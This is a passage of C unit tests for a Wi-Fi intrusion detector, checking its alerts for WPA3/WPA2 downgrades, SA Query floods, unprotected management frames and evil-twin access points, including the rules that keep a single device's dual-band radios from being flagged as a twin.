    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t a[6] = { 0x00, 0x11, 0x22, 0, 0, 1 };
    uint8_t b[6] = { 0xaa, 0xbb, 0xcc, 0, 0, 2 };
    add_beacon_akm(&s, "Corp", a, "WPA3", RSN_AKM_SAE_EXT);
    add_beacon_akm(&s, "Corp", b, "WPA2", RSN_AKM_FT_PSK);
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_SAE_PSK_SPLIT) >= 0);
}

static void test_sae_psk_split_fires_once_per_ssid(void) {
    /* Three PSK-only BSSIDs under one SSID is one finding, not three.
     * The dedup key is the SSID, and the walk breaks on the first
     * match, so iteration order cannot change the alert. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t a[6] = { 0x00, 0x11, 0x22, 0, 0, 1 };
    uint8_t b[6] = { 0xaa, 0xbb, 0xcc, 0, 0, 2 };
    uint8_t c[6] = { 0xaa, 0xbb, 0xcc, 0, 0, 3 };
    add_beacon_akm(&s, "Corp", a, "WPA3", RSN_AKM_SAE);
    add_beacon_akm(&s, "Corp", b, "WPA2", RSN_AKM_PSK);
    add_beacon_akm(&s, "Corp", c, "WPA2", RSN_AKM_PSK);
    alerts_update(&s);
    int n = 0, idx = -1;
    for (int i = 0; i < s.alert_count; i++)
        if (s.alerts[i].type == ALERT_TYPE_SAE_PSK_SPLIT) { n++; idx = i; }
    ASSERT_EQ(n, 1);
    /* One row is not enough: fire() dedups on the key, so a rule that
     * kept walking would produce one row with count 2. The count is
     * shown to the operator as "how many times this happened", and two
     * BSSIDs disagreeing is one fact, not two. */
    if (idx >= 0) ASSERT_EQ(s.alerts[idx].count, 1);
}

/* ── SAE/PSK regression (#74 Detector B, temporal half) ─── */

#ifdef WITH_SQLITE
static void reg_tick(const char *ssid, uint32_t akm, time_t when,
                     const char *path) {
    sloth_state_t s; memset(&s, 0, sizeof(s));
    beacon_ap_t *b = &s.beacon_aps[s.beacon_count++];
    memset(b, 0, sizeof(*b));
    snprintf(b->ssid, sizeof(b->ssid), "%s", ssid);
    b->bssid[0] = 0x00; b->bssid[1] = 0x11; b->bssid[2] = 0x22; b->bssid[5] = 1;
    b->akm_bits  = akm;
    b->last_seen = when;
    (void)path;
    db_tick(&s, when);
}

static void test_sae_psk_regression_fires(void) {
    /* The first alert rule that reads from the database. It cannot be
     * driven from sloth_state_t at all: the evidence is what this BSSID
     * looked like yesterday. */
    char path[TEST_TMP_MAX];
    test_tmp_path(path, sizeof(path), "sloth_akmreg_XXXXXX");
    int fd = mkstemp(path);
    if (fd >= 0) close(fd);
    unlink(path);
    db_close();
    ASSERT_EQ(db_open(path), 1);

    reg_tick("Corp", RSN_AKM_SAE, 1700000000,             path);
    reg_tick("Corp", RSN_AKM_SAE, 1700000000 + 2 * 86400, path);
    reg_tick("Corp", RSN_AKM_PSK, 1700000000 + 3 * 86400, path);

    alerts_clear();
    sloth_state_t s; seed_state(&s);
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_SAE_PSK_REGRESSION);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT_EQ(s.alerts[i].sev, ALERT_SEV_CRIT);
        ASSERT(strstr(s.alerts[i].detail, "Corp") != NULL);
        ASSERT(strstr(s.alerts[i].detail, "SAE-only for 2d") != NULL);
        ASSERT(strstr(s.alerts[i].detail, "00:11:22:00:00:01") != NULL);
    }
    /* The concurrent rule has nothing to compare against — one BSSID
     * cannot disagree with itself, and the two must not double-report. */
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_SAE_PSK_SPLIT), -1);

    db_close();
    unlink(path);
}
#endif

static void test_sae_psk_regression_silent_without_a_database(void) {
    /* Without WITH_SQLITE, or with the sink closed, there is no past to
     * compare against and the rule must say nothing rather than guess
     * from the current beacon. */
    db_close();
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t a[6] = { 0x00, 0x11, 0x22, 0, 0, 1 };
    add_beacon_akm(&s, "Corp", a, "WPA2", RSN_AKM_PSK);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_SAE_PSK_REGRESSION), -1);
}

/* ── Action-frame coverage (#76) ─────────────────────────── */

/* An *unprotected* Action frame. The `protect` flag this took until
 * #124 set FC B14 over a plaintext category — a frame that cannot occur,
 * since a protected body is CCMP ciphertext — and the SA Query rule
 * test below leaned on it. The rule now sees only unprotected SA Query,
 * so that is what the test feeds it. */
static int aq_frame(uint8_t *f, uint8_t cat, const uint8_t bssid[6],
                    const uint8_t sta[6]) {
    memset(f, 0, 28);
    f[0] = 0xD0;                                 /* Action */
    f[1] = 0x00;
    memcpy(f + 4,  sta,   6);
    memcpy(f + 10, bssid, 6);
    memcpy(f + 16, bssid, 6);
    f[24] = cat;
    f[25] = 0;
    return 28;
}

static void test_sa_query_flood_alert_fires(void) {
    alerts_clear();
    saq_clear();
    uint8_t bssid[6] = {0xaa,0xbb,0xcc,0x11,0x22,0x33};
    uint8_t sta[6]   = {0x12,0x22,0x33,0x44,0x55,0x66};
    uint8_t f[64];
    time_t now = time(NULL);
    for (int i = 0; i < SAQ_FLOOD_THRESH; i++) {
        int n = aq_frame(f, ACTION_CAT_SA_QUERY, bssid, sta);
        action_observe(f, n, now);
    }
    sloth_state_t s; seed_state(&s);
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_SA_QUERY_FLOOD);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT_EQ(s.alerts[i].sev, ALERT_SEV_CRIT);
        /* The detail has to say what the storm *means* — the AP is
         * refusing spoofed disassociations, which is MFP working, not
         * the client being attacked directly. */
        ASSERT(strstr(s.alerts[i].detail, "spoofed disassociations") != NULL);
        ASSERT(strstr(s.alerts[i].detail, "aa:bb:cc:11:22:33") != NULL);
    }
    saq_clear();
}

static void test_mfp_unprotected_alert_fires(void) {
    alerts_clear();
    action_mfp_clear();
    beacon_clear();
    uint8_t bssid[6] = {0xaa,0xbb,0xcc,0x11,0x22,0x44};
    uint8_t sta[6]   = {0x12,0x22,0x33,0x44,0x55,0x66};
    beacon_rsn_t rsn; memset(&rsn, 0, sizeof(rsn));
    rsn.mfp = 2;                                 /* MFP required */
    beacon_record(bssid, "Corp", -50, 6, "WPA3", 100, &rsn);

    uint8_t f[64];
    int n = aq_frame(f, ACTION_CAT_WNM, bssid, sta);
    action_observe(f, n, time(NULL));

    sloth_state_t s; seed_state(&s);
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_MFP_UNPROTECTED);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT_EQ(s.alerts[i].sev, ALERT_SEV_CRIT);
        ASSERT(strstr(s.alerts[i].detail, "CVE-2019-16275") != NULL);
        ASSERT(strstr(s.alerts[i].detail, "MFP required") != NULL);
    }
    action_mfp_clear();
    beacon_clear();
}

static void test_action_alerts_quiet_on_an_ordinary_bss(void) {
    /* MFP capable-but-not-required with a handful of SA Queries is the
     * ordinary WPA2/WPA3 picture. Neither rule may fire on it. */
    alerts_clear();
    action_mfp_clear();
    saq_clear();
    beacon_clear();
    uint8_t bssid[6] = {0xaa,0xbb,0xcc,0x11,0x22,0x55};
    uint8_t sta[6]   = {0x12,0x22,0x33,0x44,0x55,0x66};
    beacon_rsn_t rsn; memset(&rsn, 0, sizeof(rsn));
    rsn.mfp = 1;
    beacon_record(bssid, "Guest", -50, 6, "WPA2", 100, &rsn);

    uint8_t f[64];
    time_t now = time(NULL);
    for (int i = 0; i < 3; i++) {
        int n = aq_frame(f, ACTION_CAT_SA_QUERY, bssid, sta);
        action_observe(f, n, now);
    }
    int n = aq_frame(f, ACTION_CAT_WNM, bssid, sta);
    action_observe(f, n, now);

    sloth_state_t s; seed_state(&s);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_SA_QUERY_FLOOD), -1);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_MFP_UNPROTECTED), -1);
    action_mfp_clear();
    saq_clear();
    beacon_clear();
}

/* ── BTM-steered twin marker (#76) ───────────────────────── */

static void seed_steer(sloth_state_t *s, const uint8_t steerer[6],
                       const uint8_t candidate[6], int imminent) {
    if (s->btm_steer_count >= MAX_BTM_PAIRS) return;
    btm_steer_t *st = &s->btm_steers[s->btm_steer_count++];
    memset(st, 0, sizeof(*st));
    memcpy(st->bssid, steerer, 6);
    st->sta[0] = 0x12; st->sta[5] = 0x99;
    st->req_count      = 1;
    st->imminent_count = imminent;
    memcpy(st->candidates[0], candidate, 6);
    st->candidate_count = 1;
    st->first_seen = st->last_seen = time(NULL);
}

static void test_twin_marked_when_btm_steered_at_it(void) {
    /* The chain from #76, as a marker rather than a sixth alert. The
     * link is tight on purpose: not "a steer happened and a twin
     * appeared" but "the steer named *this* BSSID as the destination". */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t legit[6] = {0x00,0x11,0x22,0,0,1};
    uint8_t rogue[6] = {0xa8,0xbb,0xcc,0,0,2};
    add_beacon(&s, "Corp", legit, "WPA2");
    add_beacon(&s, "Corp", rogue, "WPA2");
    seed_steer(&s, legit, rogue, 3);
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT(strstr(s.alerts[i].detail, "+btm-steered by 00:11:22") != NULL);
        /* The marker escalates: a twin with traffic actively pushed at
         * it is not an ambiguous same-SSID sighting. */
        ASSERT_EQ(s.alerts[i].sev, ALERT_SEV_CRIT);
    }
    /* And no separate alert type appeared — one finding, better
     * described, which is the whole point of choosing a marker. */
    int twins = 0;
    for (int k = 0; k < s.alert_count; k++)
        if (s.alerts[k].type == ALERT_TYPE_EVIL_TWIN) twins++;
    ASSERT_EQ(twins, 1);
}

static void test_twin_unmarked_without_a_matching_candidate(void) {
    /* A steer naming some *other* BSSID is ordinary 802.11v roaming
     * happening near a twin. Two things in the same minute is not a
     * chain, and treating it as one is how a correlator becomes noise. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t legit[6]  = {0x00,0x11,0x22,0,0,1};
    uint8_t rogue[6]  = {0xa8,0xbb,0xcc,0,0,2};
    uint8_t other[6]  = {0x00,0x11,0x22,0,0,9};
    add_beacon(&s, "Corp", legit, "WPA2");
    add_beacon(&s, "Corp", rogue, "WPA2");
    seed_steer(&s, legit, other, 3);
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(i >= 0);
    if (i >= 0) ASSERT(strstr(s.alerts[i].detail, "btm-steered") == NULL);
}

static void test_twin_unmarked_for_non_imminent_steers(void) {
    /* A Request without Disassociation Imminent cannot force anything —
     * the client is free to decline — and a load-balancing controller
     * emits exactly those all day. Same gate rule_btm_abuse uses. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t legit[6] = {0x00,0x11,0x22,0,0,1};
    uint8_t rogue[6] = {0xa8,0xbb,0xcc,0,0,2};
    add_beacon(&s, "Corp", legit, "WPA2");
    add_beacon(&s, "Corp", rogue, "WPA2");
    seed_steer(&s, legit, rogue, 0);          /* no imminent bit */
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(i >= 0);
    if (i >= 0) ASSERT(strstr(s.alerts[i].detail, "btm-steered") == NULL);
}

static void test_twin_steer_window_expires(void) {
    /* The steering table is durable — it survives the rate window by
     * design — so without a time bound a steer from the start of a
     * long session marks every twin seen for the rest of it. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t legit[6] = {0x00,0x11,0x22,0,0,1};
    uint8_t rogue[6] = {0xa8,0xbb,0xcc,0,0,2};
    add_beacon(&s, "Corp", legit, "WPA2");
    add_beacon(&s, "Corp", rogue, "WPA2");
    seed_steer(&s, legit, rogue, 3);
    s.btm_steers[0].last_seen = time(NULL) - 4000;
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(i >= 0);
    if (i >= 0) ASSERT(strstr(s.alerts[i].detail, "btm-steered") == NULL);
}

static void test_weak_strong_twin_also_names_the_steerer(void) {
    /* The CRIT branch is already CRIT, so the marker only annotates —
     * but naming the steering AP is the actionable half: which radio is
     * pushing clients at the rogue, not just that a rogue exists. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t weak[6]   = {0xa8,0xbb,0xcc,0,0,2};
    uint8_t strong[6] = {0x00,0x11,0x22,0,0,1};
    add_beacon(&s, "Cafe", weak,   "OPEN");
    add_beacon(&s, "Cafe", strong, "WPA2");
    seed_steer(&s, strong, weak, 2);
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT(strstr(s.alerts[i].detail, "+btm-steered by 00:11:22") != NULL);
        ASSERT_EQ(s.alerts[i].sev, ALERT_SEV_CRIT);
    }
}

/* ── One device is not a twin pair (#188) ────────────────────
 *
 * A field sensor's CRIT twin rows for a week were all one box's own
 * radios. Each test below seeds the shape the issue names and holds one
 * guard alone responsible for the silence, because the guards overlap:
 * a dual-band pair inside the first-seen window is excused by the
 * sibling test AND by the band rule AND by the confidence gate, and a
 * test that leans on all three proves none of them. The mutation run
 * against each is named in its comment (all 2026-11-11).
 *
 * The states are static for the reason given at
 * test_evil_twin_confidence_is_independent_of_severity: three of them
 * do not fit one stack frame. seed_state() zeroes each before use. */

/* Shape a seeded AP as one radio of a pair: where it is and when the
 * table first heard it. add_beacon() leaves first_seen 0 ("unknown"),
 * which the sibling test never accepts. */
static void twin_radio(sloth_state_t *s, int idx, int channel,
                       time_t first_seen, uint32_t vendor_ies_hash) {
    s->beacon_aps[idx].channel            = channel;
    s->beacon_aps[idx].first_seen         = first_seen;
    s->beacon_aps[idx].fp.vendor_ies_hash = vendor_ies_hash;
}

/* The residential router of the issue: adjacent addresses, channel 6
 * and channel 157, heard two seconds apart, different vendor IEs.
 *
 * The first block is the field shape. Its silence is over-determined
 * (sibling test, band rule), so it went red only with BOTH removed:
 * twin_pair_is_sibling() returning 0 and `same_band` forced to 1 gave a
 * WARN at 20 %.
 *
 * The second block isolates the sibling test: a steer from an unrelated
 * address aimed at one radio is hard evidence on any real pair, and it
 * is the one signal neither the band rule, the U/L bit nor the
 * confidence gate can excuse. With twin_pair_is_sibling() returning 0
 * and nothing else changed, that block went red (CRIT, class=impostor). */
static void test_twin_dual_band_radios_of_one_device_are_silent(void) {
    time_t t0 = time(NULL) - 900;
    uint8_t r24[6] = {0x28,0x25,0x5f,0x10,0x20,0x14};
    uint8_t r5[6]  = {0x28,0x25,0x5f,0x10,0x20,0x1c};

    alerts_clear();
    static sloth_state_t s; seed_state(&s);
    add_beacon(&s, "HomeNet", r24, "WPA2");
    add_beacon(&s, "HomeNet", r5,  "WPA2");
    twin_radio(&s, 0,   6, t0,     0x1111u);
    twin_radio(&s, 1, 157, t0 + 2, 0x2222u);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EVIL_TWIN), -1);

    twin_evidence_t ev;
    ASSERT_EQ(twin_evidence_score(&s, &s.beacon_aps[0], &s.beacon_aps[1],
                                  time(NULL), &ev), 0);
    ASSERT_EQ(ev.sibling, 1);
    ASSERT_EQ(ev.positive, 0);
    ASSERT_EQ(ev.hashes_differ, 0);
    ASSERT_EQ(ev.same_oui, 0);      /* cleared: no pair to describe */

    alerts_clear();
    static sloth_state_t t; seed_state(&t);
    uint8_t mesh[6] = {0x3c,0x52,0xa1,0x01,0x02,0x03};
    add_beacon(&t, "HomeNet", r24, "WPA2");
    add_beacon(&t, "HomeNet", r5,  "WPA2");
    twin_radio(&t, 0,   6, t0,     0x1111u);
    twin_radio(&t, 1, 157, t0 + 2, 0x2222u);
    seed_steer(&t, mesh, r5, 3);
    alerts_update(&t);
    ASSERT_EQ(find_alert(&t, ALERT_TYPE_EVIL_TWIN), -1);

    /* The window is a bound, not a formality: the same two radios first
     * heard a minute apart are not excused by the sibling test, so the
     * steer counts again. (This is the half that fails if the window
     * check is dropped and everything near and cross-band is a sibling.) */
    alerts_clear();
    static sloth_state_t u; seed_state(&u);
    add_beacon(&u, "HomeNet", r24, "WPA2");
    add_beacon(&u, "HomeNet", r5,  "WPA2");
    twin_radio(&u, 0,   6, t0,      0x1111u);
    twin_radio(&u, 1, 157, t0 + 60, 0x2222u);
    seed_steer(&u, mesh, r5, 3);
    alerts_update(&u);
    int idx = find_alert(&u, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)u.alerts[idx].sev, (int)ALERT_SEV_CRIT);
}

/* The band rule alone. The same router heard ten minutes apart, as a
 * moving sensor does when 2.4 GHz carries further than 5 GHz: outside
 * the sibling window, so only "a vendor-IE hash is compared within one
 * band" keeps it quiet.
 *
 * Mutation: `same_band` forced to 1 in twin_evidence_score; the
 * no-alert assertion and hashes_differ == 0 both went red. */
static void test_twin_vendor_ie_hash_is_not_compared_across_bands(void) {
    time_t t0 = time(NULL) - 900;
    uint8_t r24[6] = {0x28,0x25,0x5f,0x10,0x20,0x14};
    uint8_t r5[6]  = {0x28,0x25,0x5f,0x10,0x20,0x1c};

    alerts_clear();
    static sloth_state_t s; seed_state(&s);
    add_beacon(&s, "HomeNet", r24, "WPA2");
    add_beacon(&s, "HomeNet", r5,  "WPA2");
    twin_radio(&s, 0,   6, t0,       0x1111u);
    twin_radio(&s, 1, 157, t0 + 600, 0x2222u);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EVIL_TWIN), -1);

    twin_evidence_t ev;
    twin_evidence_score(&s, &s.beacon_aps[0], &s.beacon_aps[1],
                        time(NULL), &ev);
    ASSERT_EQ(ev.sibling, 0);
    ASSERT_EQ(ev.hashes_differ, 0);

    /* Same band, same hashes: the signal is still there to be had. */
    twin_radio(&s, 1, 11, t0 + 600, 0x2222u);
    twin_evidence_score(&s, &s.beacon_aps[0], &s.beacon_aps[1],
                        time(NULL), &ev);
    ASSERT_EQ(ev.hashes_differ, 1);

    /* An unknown band is "cannot say", which is not "same". */
    twin_radio(&s, 1, 0, t0 + 600, 0x2222u);
    twin_evidence_score(&s, &s.beacon_aps[0], &s.beacon_aps[1],
                        time(NULL), &ev);
    ASSERT_EQ(ev.hashes_differ, 0);
}

/* The vehicle hotspot of the issue: both addresses locally
 * administered, the second band's derived by complementing octets 1-2
 * (0x47 ^ 0xff = 0xb8, 0x43 ^ 0xff = 0xbc). Three differing leading
 * bytes used to be read as a second vendor and earn TWIN_W_DIFF_OUI.
 *
 * Seeded outside the sibling window so the U/L-bit check stands alone.
 * Mutation: bssid_is_laa() returning 0; diff_oui == 0 and the no-alert
 * assertion went red (WARN at 20 %, "vendor OUI differs"). */
static void test_twin_locally_administered_bssids_have_no_oui(void) {
    time_t t0 = time(NULL) - 900;
    uint8_t g24[6] = {0x02,0x47,0x43,0x5a,0x10,0x01};
    uint8_t g5[6]  = {0x02,0xb8,0xbc,0x5a,0x10,0x01};

    alerts_clear();
    static sloth_state_t s; seed_state(&s);
    add_beacon(&s, "CHEVROLET1234", g24, "WPA2");
    add_beacon(&s, "CHEVROLET1234", g5,  "WPA2");
    twin_radio(&s, 0,   6, t0,       0x1111u);
    twin_radio(&s, 1, 149, t0 + 600, 0x2222u);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EVIL_TWIN), -1);

    twin_evidence_t ev;
    ASSERT_EQ(twin_evidence_score(&s, &s.beacon_aps[0], &s.beacon_aps[1],
                                  time(NULL), &ev), 0);
    ASSERT_EQ(ev.sibling, 0);
    ASSERT_EQ(ev.diff_oui, 0);
    ASSERT_EQ(ev.same_oui, 0);
    ASSERT_EQ(ev.positive, 0);
    ASSERT_EQ(ev.context, 0);

    /* One locally administered half is enough: there is still only one
     * OUI, and nothing to compare it with. */
    uint8_t global[6] = {0x3c,0x52,0xa1,0x01,0x02,0x03};
    memcpy(s.beacon_aps[1].bssid, global, 6);
    twin_evidence_score(&s, &s.beacon_aps[0], &s.beacon_aps[1],
                        time(NULL), &ev);
    ASSERT_EQ(ev.diff_oui, 0);
    ASSERT_EQ(ev.same_oui, 0);

    /* And on ONE band, where the vendor-IE mismatch does count, the
     * pair is reported but cannot be critical: 35 with no OUI to add is
     * under TWIN_CRIT_MIN_CONF. Went red (CRIT) with the confidence
     * gate in rule_evil_twin removed.
     *
     * A minute apart, not the ten this block had until ruling 3b: at
     * ten minutes the second half is a late arrival and the pair is
     * CRIT at 55 (test_twin_late_arrival_lifts_a_locally_administered_
     * rogue). With the gap left at 600 s these two assertions were the
     * ones that went red when the signal was added, which is the
     * "WARN before" half of that test. */
    alerts_clear();
    static sloth_state_t t; seed_state(&t);
    add_beacon(&t, "CHEVROLET1234", g24, "WPA2");
    add_beacon(&t, "CHEVROLET1234", g5,  "WPA2");
    twin_radio(&t, 0, 6,  t0,      0x1111u);
    twin_radio(&t, 1, 11, t0 + 60, 0x2222u);
    alerts_update(&t);
    int idx = find_alert(&t, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)t.alerts[idx].sev, (int)ALERT_SEV_WARN);
    ASSERT_EQ(t.alerts[idx].confidence, TWIN_W_IE_HASH);
    ASSERT(strstr(t.alerts[idx].detail, "same-vendor-OUI") == NULL);
}

/* The gateway of the issue: :e7 tells a client to move to :e6 under
 * Disassociation Imminent. That is band steering, and it was scored as
 * the #76 chain: +25, hard, CRIT at 10 %, class=impostor.
 *
 * Both radios on one band with no first_seen, so the sibling test
 * cannot be what excuses them. Mutation: the sibling-address check in
 * btm_steered_to() removed; steered == 0, hard == 0 and the no-alert
 * assertion went red (CRIT). */
static void test_twin_self_steer_is_not_a_hard_signal(void) {
    uint8_t e6[6] = {0x64,0x67,0x72,0x10,0x20,0xe6};
    uint8_t e7[6] = {0x64,0x67,0x72,0x10,0x20,0xe7};

    alerts_clear();
    static sloth_state_t s; seed_state(&s);
    add_beacon(&s, "HomeGW", e6, "WPA2");
    add_beacon(&s, "HomeGW", e7, "WPA2");
    seed_steer(&s, e7, e6, 3);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EVIL_TWIN), -1);

    twin_evidence_t ev;
    ASSERT_EQ(twin_evidence_score(&s, &s.beacon_aps[0], &s.beacon_aps[1],
                                  time(NULL), &ev), 0);
    ASSERT_EQ(ev.steered, 0);
    ASSERT_EQ(ev.self_steer, 1);
    ASSERT_EQ(ev.hard, 0);
    ASSERT_EQ((int)twin_classify(&ev), (int)TWIN_CLASS_UNKNOWN);

    /* A second row from somewhere else naming the same radio is still a
     * steer at the pair: the device's own row must not shadow it. */
    uint8_t other[6] = {0x3c,0x52,0xa1,0x01,0x02,0x03};
    seed_steer(&s, other, e6, 3);
    twin_evidence_score(&s, &s.beacon_aps[0], &s.beacon_aps[1],
                        time(NULL), &ev);
    ASSERT_EQ(ev.steered, 1);
    ASSERT_EQ(ev.hard, 1);
}

/* What all of the above must not cost: a second transmitter, a
 * different globally administered OUI, the same band, contradicting
 * vendor IEs. 20 + 35 clears TWIN_CRIT_MIN_CONF and nothing deducts.
 *
 * Heard a minute after the network it copies, and then an hour
 * after: the same row both times. Two globally administered addresses
 * are scored on their OUIs, and the late arrival is kept for the pair
 * that has none to compare (owner ruling on review; this block pinned
 * 75 and the marker before it).
 *
 * Mutation (2026-11-11): the locally-administered test dropped from
 * the late-arrival block in twin_evidence_score; the second block read
 * 75 with the marker. */
static void test_twin_second_transmitter_same_band_is_still_crit(void) {
    time_t now = time(NULL);
    uint8_t real[6]  = {0x00,0x11,0x22,0x33,0x44,0x55};
    uint8_t rogue[6] = {0x3c,0x52,0xa1,0x01,0x02,0x03};

    alerts_clear();
    static sloth_state_t s; seed_state(&s);
    add_beacon(&s, "CorpWiFi", real,  "WPA2");
    add_beacon(&s, "CorpWiFi", rogue, "WPA2");
    twin_radio(&s, 0, 6, now - 3600, 0x1111u);
    twin_radio(&s, 1, 6, now - 3540, 0x2222u);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    ASSERT_EQ(s.alerts[idx].confidence, TWIN_W_DIFF_OUI + TWIN_W_IE_HASH);
    ASSERT(s.alerts[idx].confidence >= TWIN_CRIT_MIN_CONF);
    ASSERT(strstr(s.alerts[idx].detail,
                  "vendor-IE fingerprint differs") != NULL);
    ASSERT(strstr(s.alerts[idx].detail, "late-arrival") == NULL);

    alerts_clear();
    twin_radio(&s, 1, 6, now - 30, 0x2222u);
    alerts_update(&s);
    idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    ASSERT_EQ(s.alerts[idx].confidence, 20 + 35);
    ASSERT(strstr(s.alerts[idx].detail, "late-arrival") == NULL);
    twin_evidence_t evg;
    twin_evidence_score(&s, &s.beacon_aps[0], &s.beacon_aps[1], now, &evg);
    ASSERT_EQ(evg.late_arrival, 0);

    /* Address distance is not an alibi on its own. A copy two bytes
     * from its victim on the victim's own band, and one on another band
     * that turned up an hour late, are both still pairs. */
    twin_evidence_t ev;
    uint8_t near[6] = {0x00,0x11,0x22,0x33,0x44,0x99};
    memcpy(s.beacon_aps[1].bssid, near, 6);
    twin_evidence_score(&s, &s.beacon_aps[0], &s.beacon_aps[1], now, &ev);
    ASSERT_EQ(ev.sibling, 0);
    s.beacon_aps[1].channel = 36;
    twin_evidence_score(&s, &s.beacon_aps[0], &s.beacon_aps[1], now, &ev);
    ASSERT_EQ(ev.sibling, 0);
    s.beacon_aps[1].first_seen = s.beacon_aps[0].first_seen + 3;
    twin_evidence_score(&s, &s.beacon_aps[0], &s.beacon_aps[1], now, &ev);
    ASSERT_EQ(ev.sibling, 1);
}

/* The inventory outranks the sibling test, as it outranks everything
 * observed: a BSSID the operator left out of a declared SSID is
 * reported even when it looks exactly like the approved radio's other
 * band. */
static void test_twin_sibling_does_not_excuse_an_inventory_mismatch(void) {
    time_t t0 = time(NULL) - 900;
    uint8_t declared[6] = {0xa8,0xbb,0xcc,0x00,0x11,0x22};
    uint8_t beside[6]   = {0xa8,0xbb,0xcc,0x00,0x11,0x23};

    ASSERT_EQ(use_inventory(INV_CORP), 1);
    alerts_clear();
    static sloth_state_t s; seed_state(&s);
    add_beacon(&s, "CorpWiFi", declared, "WPA2");
    add_beacon(&s, "CorpWiFi", beside,   "WPA2");
    twin_radio(&s, 0,  6, t0,     0);
    twin_radio(&s, 1, 36, t0 + 1, 0);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    ASSERT(strstr(s.alerts[idx].detail, "not in inventory") != NULL);
    no_inventory();
}

/* The edges of the sibling test, read straight off the scorer. The
 * tests above sit well inside each bound (gaps of 2 s and 60 s, one
 * differing byte, both bands known), so a window of 59 s, a byte limit
 * of 1 or 3, and "unknown band counts as another band" all passed them.
 *
 * Mutations (2026-11-11), each red here and nowhere else in the #188
 * suite: `gap <= TWIN_SIBLING_WINDOW_S` made `<` (the +10 s rows);
 * TWIN_SIBLING_WINDOW_S 59 (the +11 s rows); TWIN_SIBLING_MAX_DIFF_BYTES
 * 1 (the complemented pair) and 3 (the three-byte pair); the UNKNOWN
 * band test dropped from twin_pair_is_sibling (channel 0); the
 * first_seen == 0 test dropped (both unset); the CH_SRC_HE_6GHZ line
 * dropped from twin_ap_band (2.4 GHz ch 1 beside 6 GHz ch 1). */
static int sib_of(const sloth_state_t *s) {
    twin_evidence_t ev;
    twin_evidence_score(s, &s->beacon_aps[0], &s->beacon_aps[1],
                        time(NULL), &ev);
    return ev.sibling;
}

static void test_twin_sibling_test_boundaries(void) {
    time_t t0 = time(NULL) - 900;
    uint8_t r24[6] = {0x28,0x25,0x5f,0x10,0x20,0x14};
    uint8_t r5[6]  = {0x28,0x25,0x5f,0x10,0x20,0x1c};

    alerts_clear();
    static sloth_state_t s; seed_state(&s);
    add_beacon(&s, "HomeNet", r24, "WPA2");
    add_beacon(&s, "HomeNet", r5,  "WPA2");

    /* The window is inclusive at 10 s and closed at 11, whichever
     * radio was heard first. Literals, not TWIN_SIBLING_WINDOW_S: the
     * figure is the issue's 1-3 s observation times three, every second
     * added to it is a second a copy on another band can arrive in and
     * be taken for the original's own radio, and a test written in
     * terms of the constant follows it wherever it is moved. */
    twin_radio(&s, 0,   6, t0, 0);
    twin_radio(&s, 1, 157, t0 + 10, 0);
    ASSERT_EQ(sib_of(&s), 1);
    twin_radio(&s, 1, 157, t0 + 11, 0);
    ASSERT_EQ(sib_of(&s), 0);
    twin_radio(&s, 0,   6, t0 + 10, 0);
    twin_radio(&s, 1, 157, t0, 0);
    ASSERT_EQ(sib_of(&s), 1);
    twin_radio(&s, 0,   6, t0 + 11, 0);
    ASSERT_EQ(sib_of(&s), 0);

    /* One band is two transmitters, however close the addresses and
     * the first sightings. */
    twin_radio(&s, 0,  6, t0,     0);
    twin_radio(&s, 1, 11, t0 + 2, 0);
    ASSERT_EQ(sib_of(&s), 0);

    /* "Cannot say" is not "another band": channel 0 on either half, or
     * on both. */
    twin_radio(&s, 1, 0, t0 + 2, 0);
    ASSERT_EQ(sib_of(&s), 0);
    twin_radio(&s, 0, 0, t0, 0);
    ASSERT_EQ(sib_of(&s), 0);

    /* Nor is an unset first_seen "the same moment": two entries that
     * never recorded one are zero seconds apart by subtraction. */
